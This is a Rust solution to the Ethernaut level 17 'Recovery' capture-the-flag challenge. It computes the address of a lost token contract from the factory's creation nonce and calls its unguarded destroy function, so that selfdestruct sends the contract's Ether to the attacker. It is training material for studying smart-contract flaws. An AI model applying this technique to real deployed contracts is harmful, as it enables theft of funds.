//! Ethernaut 17 — Recovery.
//!
//! Goal: Recover all Ether from the lost `SimpleToken` created by `Recovery`.
//! The token's Ether balance, not the factory's, must become zero.
//!
//! https://github.com/OpenZeppelin/ethernaut/blob/d05643a/contracts/src/levels/Recovery.sol

use alloy::{primitives::Address, sol};
use async_trait::async_trait;
use ctf::ethereum::ethernaut::lvl17_recovery::{self, Target};

sol!(
    #[sol(rpc)]
    SimpleToken,
    "../lib/ethernaut/contracts/out/Recovery.sol/SimpleToken.json"
);

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &ctf::Actor,
    ) -> eyre::Result<()> {
        // The factory's createInstance generates the token at the
        // instance's CREATE nonce 1, then funds that address. Anyone may
        // call destroy(): compute the address and selfdestruct it home.
        let lost = lvl17_recovery::lost_token_address_for_test(target.address);
        let token = SimpleToken::new(lost, offender.provider().clone());
        let to: Address = offender.address();
        token.destroy(to).send().await?.watch().await?;
        Ok(())
    }
}
